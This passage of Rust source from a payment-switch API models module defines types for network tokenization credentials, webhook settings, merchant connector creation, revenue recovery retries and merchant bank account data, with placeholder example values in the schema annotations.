/// The credentials required for calling the network tokenization provider APIs
#[derive(Clone, Debug, Deserialize, ToSchema, Serialize)]
#[serde(deny_unknown_fields)]
#[serde(rename_all = "snake_case")]
pub enum NetworkTokeizationProviderCredentials {
    /// The merchant's own credentials with the network tokenization provider. Not accepted for a
    /// connected merchant, which uses those of its platform merchant.
    InternalNetworkTokenService(InternalNetworkTokenizationCredentials),
    /// Only for a connected merchant: its sub-merchant ID in the network tokenization provider
    /// account of its platform merchant. Its network tokens are created under this sub-merchant,
    /// with the credentials of the platform merchant.
    SubMerchantId(String),
}

#[derive(Clone, Debug, Deserialize, ToSchema, Serialize)]
#[serde(deny_unknown_fields)]
#[serde(rename_all = "snake_case")]
pub struct InternalNetworkTokenizationCredentials {
    /// The API key to contact the network tokenization provider
    #[schema(value_type = String, max_length = 255, example = "MDRFRDU3Mzc1Q0Q0N2893727712QzQjJEQzlENTBCOg==")]
    pub token_service_api_key: Secret<String>,

    /// The public key to encrypt the card details before sending to the network tokenization provider.
    /// Must be a PEM encoded RSA key of at least 2048 bits
    #[schema(value_type = String, example = "-----BEGIN PUBLIC KEY-----\nsom8723hj1bajhgd123==\n-----END PUBLIC KEY-----")]
    pub public_key: Secret<String>,

    /// The private key to decrypt the tokenized card details received from the network tokenization provider.
    /// Must be a PEM encoded RSA key of at least 2048 bits
    #[schema(value_type = String, example = "-----BEGIN RSA PRIVATE KEY-----\n897238huhbsdbjh12==\n-----END RSA PRIVATE KEY-----")]
    pub private_key: Secret<String>,

    /// The key_id used in encryption
    #[schema(value_type = String, max_length = 255, example = "key_1ac9895a6d85414897213gahdac838a8")]
    pub key_id: Secret<String>,

    /// The merchant ID with the network tokenization provider. When given, it is sent as the
    /// `x-merchant-id` header on the requests made with these credentials
    #[serde(skip_serializing_if = "Option::is_none")]
    pub token_service_merchant_id: Option<String>,
}

const VISIBLE_CREDENTIAL_CHARS: usize = 4;

/// Network tokenization credentials as returned in API responses.
/// The encryption keys are never returned, and the API key only shows its last four characters.
#[derive(Clone, Debug, ToSchema, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum NetworkTokenizationCredentialsResponse {
    InternalNetworkTokenService(MaskedInternalNetworkTokenizationCredentials),
    /// The sub-merchant ID of a connected merchant
    SubMerchantId(String),
}

#[derive(Clone, Debug, ToSchema, Serialize)]
pub struct MaskedInternalNetworkTokenizationCredentials {
    /// The last four characters of the API key used to contact the network tokenization provider
    #[schema(example = "Og==")]
    pub token_service_api_key_last_four: String,
}

impl From<NetworkTokeizationProviderCredentials> for NetworkTokenizationCredentialsResponse {
    fn from(credentials: NetworkTokeizationProviderCredentials) -> Self {
        match credentials {
            NetworkTokeizationProviderCredentials::InternalNetworkTokenService(credentials) => {
                Self::InternalNetworkTokenService(MaskedInternalNetworkTokenizationCredentials {
                    token_service_api_key_last_four: mask_sensitive_field(
                        credentials.token_service_api_key.peek(),
                        VISIBLE_CREDENTIAL_CHARS,
                    ),
                })
            }
            NetworkTokeizationProviderCredentials::SubMerchantId(sub_merchant_id) => {
                Self::SubMerchantId(sub_merchant_id)
            }
        }
    }
}

#[derive(Clone, Debug, Deserialize, ToSchema, Serialize, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct PrimaryBusinessDetails {
    #[schema(value_type = CountryAlpha2)]
    pub country: api_enums::CountryAlpha2,
    #[schema(example = "food")]
    pub business: String,
}

#[derive(Clone, Debug, Deserialize, ToSchema, Serialize)]
#[serde(deny_unknown_fields)]
pub struct WebhookDetailsRequest {
    ///The version for Webhook
    #[schema(max_length = 255, example = "1.0.2")]
    pub webhook_version: Option<String>,

    ///The user name for Webhook login
    #[schema(max_length = 255, example = "ekart_retail")]
    pub webhook_username: Option<String>,

    ///The password for Webhook login
    #[schema(value_type = Option<String>, max_length = 255, example = "ekart@123")]
    pub webhook_password: Option<Secret<String>>,

    /// The HTTP or HTTPS webhook URL. DNS must resolve to public addresses. Must not be empty;
    /// omit this field entirely to leave an existing stored webhook URL unchanged.
    #[schema(value_type = Option<String>, min_length = 1, example = "https://www.ekart.com/webhooks")]
    pub webhook_url: Option<Secret<common_utils::outbound_url::SafeOutboundUrl>>,

    /// If this property is true, a webhook message is posted whenever a new payment is created
    #[schema(example = true)]
    pub payment_created_enabled: Option<bool>,

    /// If this property is true, a webhook message is posted whenever a payment is successful
    #[schema(example = true)]
    pub payment_succeeded_enabled: Option<bool>,

    /// If this property is true, a webhook message is posted whenever a payment fails
    #[schema(example = true)]
    pub payment_failed_enabled: Option<bool>,

    /// List of payment statuses that triggers a webhook for payment intents
    #[schema(value_type = Vec<IntentStatus>, example = json!(["succeeded", "failed", "partially_captured", "requires_merchant_action"]))]
    pub payment_statuses_enabled: Option<HashSet<api_enums::IntentStatus>>,

    /// List of refund statuses that triggers a webhook for refunds
    #[schema(value_type = Vec<RefundStatus>, example = json!(["success", "failure"]))]
    pub refund_statuses_enabled: Option<HashSet<api_enums::RefundStatus>>,

    /// List of payout statuses that triggers a webhook for payouts
    #[cfg(feature = "payouts")]
    #[schema(value_type = Option<Vec<PayoutStatus>>, example = json!(["success", "failed"]))]
    pub payout_statuses_enabled: Option<HashSet<api_enums::PayoutStatus>>,

    /// List of dispute statuses that trigger outgoing webhooks for disputes
    #[schema(value_type = Option<Vec<DisputeStatus>>, example = json!(["dispute_opened", "dispute_won"]))]
    pub dispute_statuses_enabled: Option<HashSet<api_enums::DisputeStatus>>,

    /// List of mandate statuses that trigger outgoing webhooks for mandates
    #[schema(value_type = Option<Vec<MandateStatus>>, example = json!(["active", "inactive"]))]
    pub mandate_statuses_enabled: Option<HashSet<api_enums::MandateStatus>>,

    /// List of invoice statuses that trigger outgoing webhooks for subscriptions
    #[schema(value_type = Option<Vec<InvoiceStatus>>, example = json!(["invoice_paid"]))]
    pub invoice_statuses_enabled: Option<HashSet<api_enums::InvoiceStatus>>,
}

#[derive(Clone, Debug, Deserialize, ToSchema, Serialize)]
#[serde(deny_unknown_fields)]
pub struct WebhookDetailsResponse {
    ///The version for Webhook
    #[schema(max_length = 255, example = "1.0.2")]
    pub webhook_version: Option<String>,

    ///The user name for Webhook login
    #[schema(max_length = 255, example = "ekart_retail")]
    pub webhook_username: Option<String>,

    ///The password for Webhook login
    #[schema(value_type = Option<String>, max_length = 255, example = "ekart@123")]
    pub webhook_password: Option<Secret<String>>,

    ///The url for the webhook endpoint
    #[schema(value_type = Option<String>, example = "https://www.ekart.com/webhooks")]
    pub webhook_url: Option<Secret<String>>,

    /// If this property is true, a webhook message is posted whenever a new payment is created
    #[schema(example = true)]
    pub payment_created_enabled: Option<bool>,

    /// If this property is true, a webhook message is posted whenever a payment is successful
    #[schema(example = true)]
    pub payment_succeeded_enabled: Option<bool>,

    /// If this property is true, a webhook message is posted whenever a payment fails
    #[schema(example = true)]
    pub payment_failed_enabled: Option<bool>,

    /// List of payment statuses that triggers a webhook for payment intents
    #[schema(value_type = Vec<IntentStatus>, example = json!(["succeeded", "failed", "partially_captured", "requires_merchant_action"]))]
    pub payment_statuses_enabled: Option<HashSet<api_enums::IntentStatus>>,

    /// List of refund statuses that triggers a webhook for refunds
    #[schema(value_type = Vec<RefundStatus>, example = json!(["success", "failure"]))]
    pub refund_statuses_enabled: Option<HashSet<api_enums::RefundStatus>>,

    /// List of payout statuses that triggers a webhook for payouts
    #[cfg(feature = "payouts")]
    #[schema(value_type = Option<Vec<PayoutStatus>>, example = json!(["success", "failed"]))]
    pub payout_statuses_enabled: Option<HashSet<api_enums::PayoutStatus>>,

    /// List of dispute statuses that trigger outgoing webhooks for disputes
    #[schema(value_type = Option<Vec<DisputeStatus>>, example = json!(["dispute_opened", "dispute_won"]))]
    pub dispute_statuses_enabled: Option<HashSet<api_enums::DisputeStatus>>,

    /// List of mandate statuses that trigger outgoing webhooks for mandates
    #[schema(value_type = Option<Vec<MandateStatus>>, example = json!(["active", "inactive"]))]
    pub mandate_statuses_enabled: Option<HashSet<api_enums::MandateStatus>>,

    /// List of invoice statuses that trigger outgoing webhooks for subscriptions
    #[schema(value_type = Option<Vec<InvoiceStatus>>, example = json!(["invoice_paid"]))]
    pub invoice_statuses_enabled: Option<HashSet<api_enums::InvoiceStatus>>,
}

impl From<WebhookDetailsRequest> for WebhookDetailsResponse {
    fn from(item: WebhookDetailsRequest) -> Self {
        Self {
            webhook_version: item.webhook_version,
            webhook_username: item.webhook_username,
            webhook_password: item.webhook_password,
            webhook_url: item
                .webhook_url
                .map(|url| Secret::new(url.expose().get_string_repr().to_owned())),
            payment_created_enabled: item.payment_created_enabled,
            payment_failed_enabled: item.payment_failed_enabled,
            payment_succeeded_enabled: item.payment_succeeded_enabled,
            payment_statuses_enabled: item.payment_statuses_enabled,
            refund_statuses_enabled: item.refund_statuses_enabled,
            #[cfg(feature = "payouts")]
            payout_statuses_enabled: item.payout_statuses_enabled,
            dispute_statuses_enabled: item.dispute_statuses_enabled,
            mandate_statuses_enabled: item.mandate_statuses_enabled,
            invoice_statuses_enabled: item.invoice_statuses_enabled,
        }
    }
}

impl WebhookDetailsRequest {
    fn validate_statuses<T>(statuses: &HashSet<T>, status_type_name: &str) -> Result<(), String>
    where
        T: strum::IntoEnumIterator + Copy + Eq + std::hash::Hash + std::fmt::Debug,
        T: Into<Option<api_enums::EventType>>,
    {
        let valid_statuses: HashSet<T> = T::iter().filter(|s| (*s).into().is_some()).collect();

        statuses
            .iter()
            .find(|status| !valid_statuses.contains(status))
            .map_or(Ok(()), |status| {
                Err(format!(
                    "Invalid {status_type_name} webhook status provided: {status:?}"
                ))
            })
    }

    pub fn validate(&self) -> Result<(), String> {
        if let Some(payment_statuses) = &self.payment_statuses_enabled {
            Self::validate_statuses(payment_statuses, "payment")?;
        }

        if let Some(refund_statuses) = &self.refund_statuses_enabled {
            Self::validate_statuses(refund_statuses, "refund")?;
        }

        #[cfg(feature = "payouts")]
        {
            if let Some(payout_statuses) = &self.payout_statuses_enabled {
                Self::validate_statuses(payout_statuses, "payout")?;
            }
        }

        if let Some(dispute_statuses) = &self.dispute_statuses_enabled {
            Self::validate_statuses(dispute_statuses, "dispute")?;
        }

        if let Some(mandate_statuses) = &self.mandate_statuses_enabled {
            Self::validate_statuses(mandate_statuses, "mandate")?;
        }

        if let Some(invoice_statuses) = &self.invoice_statuses_enabled {
            Self::validate_statuses(invoice_statuses, "invoice")?;
        }

        Ok(())
    }
}

impl WebhookDetailsResponse {
    pub fn merge(self, other: Self) -> Self {
        Self {
            webhook_version: other.webhook_version.or(self.webhook_version),
            webhook_username: other.webhook_username.or(self.webhook_username),
            webhook_password: other.webhook_password.or(self.webhook_password),
            webhook_url: other.webhook_url.or(self.webhook_url),
            payment_created_enabled: other
                .payment_created_enabled
                .or(self.payment_created_enabled),
            payment_succeeded_enabled: other
                .payment_succeeded_enabled
                .or(self.payment_succeeded_enabled),
            payment_failed_enabled: other.payment_failed_enabled.or(self.payment_failed_enabled),
            payment_statuses_enabled: other
                .payment_statuses_enabled
                .or(self.payment_statuses_enabled),
            refund_statuses_enabled: other
                .refund_statuses_enabled
                .or(self.refund_statuses_enabled),
            #[cfg(feature = "payouts")]
            payout_statuses_enabled: other
                .payout_statuses_enabled
                .or(self.payout_statuses_enabled),
            dispute_statuses_enabled: other
                .dispute_statuses_enabled
                .or(self.dispute_statuses_enabled),
            mandate_statuses_enabled: other
                .mandate_statuses_enabled
                .or(self.mandate_statuses_enabled),
            invoice_statuses_enabled: other
                .invoice_statuses_enabled
                .or(self.invoice_statuses_enabled),
        }
    }
}

#[derive(Debug, Serialize, ToSchema)]
pub struct MerchantAccountDeleteResponse {
    /// The identifier for the Merchant Account
    #[schema(max_length = 255, example = "y3oqhf46pyzuxjbcn2giaqnb44", value_type = String)]
    pub merchant_id: id_type::MerchantId,
    /// If the connector is deleted or not
    #[schema(example = false)]
    pub deleted: bool,
}

#[derive(Default, Debug, Deserialize, Serialize)]
pub struct MerchantId {
    pub merchant_id: id_type::MerchantId,
}

#[cfg(feature = "v1")]
#[derive(Debug, Deserialize, ToSchema, Serialize)]
pub struct MerchantConnectorId {
    #[schema(value_type = String)]
    pub merchant_id: id_type::MerchantId,
    #[schema(value_type = String)]
    pub merchant_connector_id: id_type::MerchantConnectorAccountId,
}

/// Marker for the one owner type whose mint outcome may reveal a webhook URL.
/// Implemented only for the merchant connector account, next to that type.
#[cfg(feature = "v1")]
pub trait WebhookUrlMintOwner {}

/// Full tokenized webhook URL, revealed exactly where a webhook token was just
/// minted: the only constructor demands the merchant connector account's mint
/// outcome as witness, so no other flow can produce one.
#[cfg(feature = "v1")]
#[derive(Clone, Debug, Serialize)]
pub struct RevealedWebhookUrl(Secret<String>);

/// Revealing a webhook URL in full is a capability of the mint outcome
/// itself, available only when the token's owner is marked as
/// [`WebhookUrlMintOwner`].
#[cfg(feature = "v1")]
pub trait RevealWebhookUrl {
    /// The freshly minted webhook URL, revealed in full.
    fn reveal_webhook_url(&self, url: Secret<String>) -> RevealedWebhookUrl;
}

#[cfg(feature = "v1")]
impl<Owner: WebhookUrlMintOwner> RevealWebhookUrl
    for common_utils::closed_loop_token::MintTokenOutcome<Owner>
{
    fn reveal_webhook_url(&self, url: Secret<String>) -> RevealedWebhookUrl {
        RevealedWebhookUrl(url)
    }
}

#[cfg(feature = "v1")]
const MASKED_TOKEN_VISIBLE_CHARS: usize = 4;

/// Tokenized webhook URL with all but the first few characters of the token
/// hidden: the only constructor applies the mask, so a full URL cannot exist
/// behind this type.
#[cfg(feature = "v1")]
#[derive(Clone, Debug, Serialize)]
pub struct MaskedWebhookUrl(Secret<String>);

#[cfg(feature = "v1")]
impl MaskedWebhookUrl {
    /// Masks `token` wherever it appears in `url`.
    pub fn new(url: Secret<String>, token: &Secret<String>) -> Self {
        let token = token.peek();
        let masked_token = format!(
            "{}****",
            token
                .chars()
                .take(MASKED_TOKEN_VISIBLE_CHARS)
                .collect::<String>()
        );
        Self(Secret::new(url.peek().replace(token, &masked_token)))
    }
}

/// Webhook URL as returned in merchant connector responses: revealed in full
/// exactly once, in the response of the operation that minted its token, and
/// masked in every other response. Both variants serialize as a plain string.
#[cfg(feature = "v1")]
#[derive(Clone, Debug, Serialize)]
#[serde(untagged)]
pub enum SecureWebhookUrl {
    /// The one-time full reveal, constructible only from a mint outcome.
    Revealed(RevealedWebhookUrl),
    /// The masked form served by every other operation.
    Masked(MaskedWebhookUrl),
}

#[cfg(feature = "v1")]
#[derive(Debug, Serialize, ToSchema)]
pub struct MerchantConnectorWebhookTokenResponse {
    /// The new webhook URL. Treat it as a secret. From the generate endpoint
    /// it is immediately the active URL; from the rotate endpoint it carries a
    /// candidate token, and the previous URL stays active until the connector
    /// is seen calling this one.
    #[schema(value_type = String)]
    pub webhook_url: RevealedWebhookUrl,
}

#[cfg(feature = "v1")]
impl common_utils::events::ApiEventMetric for MerchantConnectorWebhookTokenResponse {}

#[cfg(feature = "v1")]
#[derive(Debug, Serialize, ToSchema)]
pub struct MerchantConnectorWebhookTokenRevokeResponse {
    /// Whether a retiring webhook token was revoked. `false` means no rotation
    /// grace period was in progress, so there was nothing to revoke.
    pub revoked: bool,
}

#[cfg(feature = "v1")]
impl common_utils::events::ApiEventMetric for MerchantConnectorWebhookTokenRevokeResponse {}

#[cfg(feature = "v2")]
#[derive(Debug, Deserialize, ToSchema, Serialize)]
pub struct MerchantConnectorId {
    #[schema(value_type = String)]
    pub id: id_type::MerchantConnectorAccountId,
}

#[cfg(feature = "v2")]
/// Create a new Merchant Connector for the merchant account. The connector could be a payment processor / facilitator / acquirer or specialized services like Fraud / Accounting etc."
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(deny_unknown_fields)]
pub struct MerchantConnectorCreate {
    /// Type of the Connector for the financial use case. Could range from Payments to Accounting to Banking.
    #[schema(value_type = ConnectorType, example = "payment_processor")]
    pub connector_type: api_enums::ConnectorType,

    /// Name of the Connector
    #[schema(value_type = Connector, example = "stripe")]
    pub connector_name: api_enums::Connector,

    /// This is an unique label you can generate and pass in order to identify this connector account on your Hyperswitch dashboard and reports, If not passed then if will take `connector_name`_`profile_name`. Eg: if your profile label is `default`, connector label can be `stripe_default`
    #[schema(example = "stripe_US_travel")]
    pub connector_label: Option<String>,

    /// Identifier for the profile, if not provided default will be chosen from merchant account
    #[schema(max_length = 64, value_type = String)]
    pub profile_id: id_type::ProfileId,

    /// An object containing the required details/credentials for a Connector account.
    #[schema(value_type = Option<MerchantConnectorDetails>,example = json!({ "auth_type": "HeaderKey","api_key": "Basic MyVerySecretApiKey" }))]
    pub connector_account_details: Option<pii::SecretSerdeValue>,

    /// An object containing the details about the payment methods that need to be enabled under this merchant connector account
    #[schema(value_type = PaymentMethodsEnabled)]
    pub payment_methods_enabled: Option<Vec<common_types::payment_methods::PaymentMethodsEnabled>>,

    /// Webhook details of this merchant connector
    #[schema(example = json!({
        "connector_webhook_details": {
            "merchant_secret": "1234567890987654321"
        }
    }))]
    pub connector_webhook_details: Option<MerchantConnectorWebhookDetails>,

    /// Metadata is useful for storing additional, unstructured information on an object.
    #[schema(value_type = Option<Object>,max_length = 255,example = json!({ "city": "NY", "unit": "245" }))]
    pub metadata: Option<untrusted_input::SecretUntrustedJson>,

    /// A boolean value to indicate if the connector is disabled. By default, its value is false.
    #[schema(default = false, example = false)]
    pub disabled: Option<bool>,

    /// Contains the frm configs for the merchant connector
    #[schema(example = json!(consts::FRM_CONFIGS_EG))]
    pub frm_configs: Option<Vec<FrmConfigs>>,

    /// pm_auth_config will relate MCA records to their respective chosen auth services, based on payment_method and pmt
    #[schema(value_type = Option<Object>)]
    pub pm_auth_config: Option<pii::SecretSerdeValue>,

    #[schema(value_type = Option<ConnectorStatus>, example = "inactive")]
    // By default the ConnectorStatus is Active
    pub status: Option<api_enums::ConnectorStatus>,

    /// In case the merchant needs to store any additional sensitive data
    #[schema(value_type = Option<AdditionalMerchantData>)]
    pub additional_merchant_data: Option<AdditionalMerchantData>,

    /// The connector_wallets_details is used to store wallet details such as certificates and wallet credentials
    #[schema(value_type = Option<ConnectorWalletDetails>)]
    pub connector_wallets_details: Option<ConnectorWalletDetails>,

    /// Additional data that might be required by hyperswitch, to enable some specific features.
    #[schema(value_type = Option<MerchantConnectorAccountFeatureMetadata>)]
    pub feature_metadata: Option<MerchantConnectorAccountFeatureMetadata>,
}

#[cfg(feature = "v2")]
impl MerchantConnectorCreate {
    pub fn get_transaction_type(&self) -> api_enums::TransactionType {
        match self.connector_type {
            #[cfg(feature = "payouts")]
            api_enums::ConnectorType::PayoutProcessor => api_enums::TransactionType::Payout,
            _ => api_enums::TransactionType::Payment,
        }
    }

    pub fn get_frm_config_as_secret(&self) -> Option<Vec<Secret<serde_json::Value>>> {
        match self.frm_configs.as_ref() {
            Some(frm_value) => {
                let configs_for_frm_value: Vec<Secret<serde_json::Value>> = frm_value
                    .iter()
                    .map(|config| config.encode_to_value().map(Secret::new))
                    .collect::<Result<Vec<_>, _>>()
                    .ok()?;
                Some(configs_for_frm_value)
            }
            None => None,
        }
    }

    pub fn get_connector_label(&self, profile_name: String) -> String {
        match self.connector_label.clone() {
            Some(connector_label) => connector_label,
            None => format!("{}_{}", self.connector_name, profile_name),
        }
    }
}

#[cfg(feature = "v1")]
/// Create a new Merchant Connector for the merchant account. The connector could be a payment processor / facilitator / acquirer or specialized services like Fraud / Accounting etc."
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
#[serde(deny_unknown_fields)]
pub struct MerchantConnectorCreate {
    /// Type of the Connector for the financial use case. Could range from Payments to Accounting to Banking.
    #[schema(value_type = ConnectorType, example = "payment_processor")]
    pub connector_type: api_enums::ConnectorType,
    /// Name of the Connector
    #[schema(value_type = Connector, example = "stripe")]
    pub connector_name: api_enums::Connector,
    /// This is an unique label you can generate and pass in order to identify this connector account on your Hyperswitch dashboard and reports. Eg: if your profile label is `default`, connector label can be `stripe_default`
    #[schema(example = "stripe_US_travel")]
    pub connector_label: Option<String>,

    /// Identifier for the profile, if not provided default will be chosen from merchant account
    #[schema(max_length = 64, value_type = Option<String>)]
    pub profile_id: Option<id_type::ProfileId>,

    /// An object containing the required details/credentials for a Connector account.
    #[schema(value_type = Option<MerchantConnectorDetails>,example = json!({ "auth_type": "HeaderKey","api_key": "Basic MyVerySecretApiKey" }))]
    pub connector_account_details: Option<pii::SecretSerdeValue>,

    /// An object containing the details about the payment methods that need to be enabled under this merchant connector account
    #[schema(example = json!([
        {
            "payment_method": "wallet",
            "payment_method_types": [
                "upi_collect",
                "upi_intent"
            ],
            "payment_method_issuers": [
                "labore magna ipsum",
                "aute"
            ],
            "payment_schemes": [
                "Discover",
                "Discover"
            ],
            "accepted_currencies": {
                "type": "enable_only",
                "list": ["USD", "EUR"]
            },
            "accepted_countries": {
                "type": "disable_only",
                "list": ["FR", "DE","IN"]
            },
            "minimum_amount": 1,
            "maximum_amount": 68607706,
            "recurring_enabled": true,
            "installment_payment_enabled": true
        }
    ]))]
    pub payment_methods_enabled: Option<Vec<PaymentMethodsEnabled>>,

    /// Webhook details of this merchant connector
    #[schema(example = json!({
        "connector_webhook_details": {
            "merchant_secret": "1234567890987654321"
        }
    }))]
    pub connector_webhook_details: Option<MerchantConnectorWebhookDetails>,

    /// Metadata is useful for storing additional, unstructured information on an object.
    #[schema(value_type = Option<Object>,max_length = 255,example = json!({ "city": "NY", "unit": "245" }))]
    pub metadata: Option<untrusted_input::SecretUntrustedJson>,

    /// A boolean value to indicate if the connector is in Test mode. By default, its value is false.
    #[schema(default = false, example = false)]
    pub test_mode: Option<bool>,

    /// A boolean value to indicate if the connector is disabled. By default, its value is false.
    #[schema(default = false, example = false)]
    pub disabled: Option<bool>,

    /// Contains the frm configs for the merchant connector
    #[schema(example = json!(consts::FRM_CONFIGS_EG))]
    pub frm_configs: Option<Vec<FrmConfigs>>,

    /// The business country to which the connector account is attached. Use `profile_id` instead.
    #[schema(value_type = Option<CountryAlpha2>, example = "US", deprecated)]
    pub business_country: Option<api_enums::CountryAlpha2>,

    /// The business label to which the connector account is attached. Use `profile_id` instead.
    #[schema(deprecated)]
    pub business_label: Option<String>,

    /// The business sublabel to which the connector account is attached. Use `profile_id` instead.
    #[schema(example = "chase", deprecated)]
    pub business_sub_label: Option<String>,

    /// Unique ID of the connector
    #[schema(example = "mca_5apGeP94tMts6rg3U3kR", value_type = Option<String>)]
    pub merchant_connector_id: Option<id_type::MerchantConnectorAccountId>,

    #[schema(value_type = Option<Object>)]
    pub pm_auth_config: Option<pii::SecretSerdeValue>,

    #[schema(value_type = Option<ConnectorStatus>, example = "inactive")]
    pub status: Option<api_enums::ConnectorStatus>,

    /// In case the merchant needs to store any additional sensitive data
    #[schema(value_type = Option<AdditionalMerchantData>)]
    pub additional_merchant_data: Option<AdditionalMerchantData>,

    /// The connector_wallets_details is used to store wallet details such as certificates and wallet credentials
    #[schema(value_type = Option<ConnectorWalletDetails>)]
    pub connector_wallets_details: Option<ConnectorWalletDetails>,
}

#[cfg(feature = "v1")]
impl MerchantConnectorCreate {
    pub fn get_transaction_type(&self) -> api_enums::TransactionType {
        match self.connector_type {
            #[cfg(feature = "payouts")]
            api_enums::ConnectorType::PayoutProcessor => api_enums::TransactionType::Payout,
            _ => api_enums::TransactionType::Payment,
        }
    }

    pub fn get_frm_config_as_secret(&self) -> Option<Vec<Secret<serde_json::Value>>> {
        match self.frm_configs.as_ref() {
            Some(frm_value) => {
                let configs_for_frm_value: Vec<Secret<serde_json::Value>> = frm_value
                    .iter()
                    .map(|config| config.encode_to_value().map(Secret::new))
                    .collect::<Result<Vec<_>, _>>()
                    .ok()?;
                Some(configs_for_frm_value)
            }
            None => None,
        }
    }
}

#[derive(Debug, Clone, serde::Deserialize, serde::Serialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum AdditionalMerchantData {
    OpenBankingRecipientData(MerchantRecipientData),
}

#[derive(Debug, Clone, serde::Deserialize, serde::Serialize, ToSchema)]
/// Feature metadata for merchant connector account
pub struct MerchantConnectorAccountFeatureMetadata {
    /// Revenue recovery metadata for merchant connector account
    pub revenue_recovery: Option<RevenueRecoveryMetadata>,
}

fn default_grace_period_days() -> u16 {
    30
}

#[derive(Debug, Clone, serde::Deserialize, serde::Serialize, ToSchema)]
/// Revenue recovery metadata for merchant connector account
pub struct RevenueRecoveryMetadata {
    /// The maximum number of retries allowed for an invoice. This limit is set by the merchant for each `billing connector`. Once this limit is reached, no further retries will be attempted.
    #[schema(value_type = u16, example = "15")]
    pub max_retry_count: u16,
    /// Maximum number of `billing connector` retries before revenue recovery can start executing retries.
    #[schema(value_type = u16, example = "10")]
    pub billing_connector_retry_threshold: u16,
    /// Number of cascading (static) retries an invoice may use under the hybrid static + adaptive
    /// scheme.
    #[serde(default)]
    #[schema(value_type = u16, example = "5")]
    pub max_hybrid_cascading_retry_count: u16,
    /// Grace period, in days from the invoice's billing start, within which retries are allowed
    /// for invoices of this `billing connector`. Defaults to 30 days when not provided.
    #[serde(default = "default_grace_period_days")]
    #[schema(value_type = u16, default = 30, example = "30")]
    pub grace_period_days: u16,
    /// Allow partial authorization for payments recovered through this `billing connector`.
    /// A value passed in the recovery payments API request takes priority over this. Defaults to
    /// `false` when not provided.
    #[serde(default)]
    #[schema(default = false, example = false)]
    pub enable_partial_authorization: bool,
    /// Number of merchant-initiated hard declined transactions an invoice may have; it is not
    /// retried once it has more. Defaults to 0 when not provided.
    #[serde(default)]
    #[schema(value_type = u16, default = 0, example = "0")]
    pub max_hard_decline_retries: u16,
    /// Billing account reference id is payment gateway id at billing connector end.
    /// Merchants need to provide a mapping between these merchant connector account and the corresponding account reference IDs for each `billing connector`.
    #[schema(value_type = u16, example = r#"{ "mca_vDSg5z6AxnisHq5dbJ6g": "stripe_123", "mca_vDSg5z6AumisHqh4x5m1": "adyen_123" }"#)]
    pub billing_account_reference: HashMap<id_type::MerchantConnectorAccountId, String>,
}

#[cfg(feature = "v2")]
#[derive(Debug, Clone, serde::Deserialize, serde::Serialize, ToSchema)]
/// Revenue recovery retry configuration for a profile
pub struct RevenueRecoveryConfig {
    /// The maximum number of retries allowed for an invoice. Once this limit is reached, no further retries will be attempted.
    #[schema(value_type = u16, example = "15")]
    pub max_retry_count: u16,
    /// Maximum number of `billing connector` retries before revenue recovery can start executing retries.
    #[schema(value_type = u16, example = "10")]
    pub billing_connector_retry_threshold: u16,
    /// Number of cascading (static) retries an invoice may use under the hybrid static + adaptive
    /// scheme.
    #[serde(default)]
    #[schema(value_type = u16, example = "5")]
    pub max_hybrid_cascading_retry_count: u16,
    /// Grace period, in days from the invoice's billing start, within which retries are allowed.
    /// Defaults to 30 days when not provided.
    #[serde(default = "default_grace_period_days")]
    #[schema(value_type = u16, default = 30, example = "30")]
    pub grace_period_days: u16,
    /// Allow partial authorization for recovered payments. A value passed in the recovery
    /// payments API request takes priority over this. Defaults to `false` when not provided.
    #[serde(default)]
    #[schema(default = false, example = false)]
    pub enable_partial_authorization: bool,
    /// Number of merchant-initiated hard declined transactions an invoice may have; it is not
    /// retried once it has more. Defaults to 0 when not provided.
    #[serde(default)]
    #[schema(value_type = u16, default = 0, example = "0")]
    pub max_hard_decline_retries: u16,
}

#[derive(Debug, Clone, serde::Deserialize, serde::Serialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum MerchantAccountData {
    /// IBAN-based account for international transfers
    #[schema(title = "IBAN")]
    Iban {
        /// International Bank Account Number (up to 34 characters)
        #[schema(value_type = String)]
        iban: Secret<String>,

        /// Account holder name
        name: String,
        #[schema(value_type = Option<String>)]
        #[serde(skip_serializing_if = "Option::is_none")]
        connector_recipient_id: Option<Secret<String>>,
    },
    /// UK BACS payment system
    #[schema(title = "Bacs")]
    Bacs {
        /// 8-digit UK account number
        #[schema(value_type = String)]
        account_number: Secret<String>,

        /// 6-digit UK sort code
        #[schema(value_type = String, example = "123456")]
        sort_code: Secret<String>,

        /// Account holder name
        name: String,

        #[schema(value_type = Option<String>)]
        #[serde(skip_serializing_if = "Option::is_none")]
        connector_recipient_id: Option<Secret<String>>,
    },
    /// UK Faster Payments (instant transfers)
    #[schema(title = "Faster payments")]
    FasterPayments {
        /// 8-digit UK account number
        #[schema(value_type = String)]
        account_number: Secret<String>,
        /// 6-digit UK sort code
        #[schema(value_type = String)]
        sort_code: Secret<String>,

        /// Account holder name
        name: String,

        #[schema(value_type = Option<String>)]
        #[serde(skip_serializing_if = "Option::is_none")]
        connector_recipient_id: Option<Secret<String>>,
    },

    /// SEPA payments (Euro zone)
    #[schema(title = "SEPA")]
    Sepa {
        /// IBAN for SEPA transfers
        #[schema(value_type = String, example = "FR1420041010050500013M02606")]
        iban: Secret<String>,
        /// Account holder name
        name: String,
        #[schema(value_type = Option<String>)]
        #[serde(skip_serializing_if = "Option::is_none")]
        connector_recipient_id: Option<Secret<String>>,
    },

    /// SEPA Instant payments (10-second transfers)
    #[schema(title = "SEPA instant")]
    SepaInstant {
        /// IBAN for instant SEPA transfers
        #[schema(value_type = String, example = "DE89370400440532013000")]
        iban: Secret<String>,

        /// Account holder name
        name: String,

        #[schema(value_type = Option<String>)]
        #[serde(skip_serializing_if = "Option::is_none")]
        connector_recipient_id: Option<Secret<String>>,
    },

    /// Polish Elixir payment system
    #[schema(title = "Elixir")]
    Elixir {
        /// Polish account number (26 digits)
        #[schema(value_type = String, example = "12345678901234567890123456")]
        account_number: Secret<String>,

        /// Polish IBAN (28 chars)
        #[schema(value_type = String, example = "PL27114020040000300201355387")]
        iban: Secret<String>,

        /// Account holder name
        name: String,

        #[schema(value_type = Option<String>)]
        #[serde(skip_serializing_if = "Option::is_none")]
        connector_recipient_id: Option<Secret<String>>,
    },

    /// Swedish Bankgiro system
    #[schema(title = "Bankgiro")]
    Bankgiro {
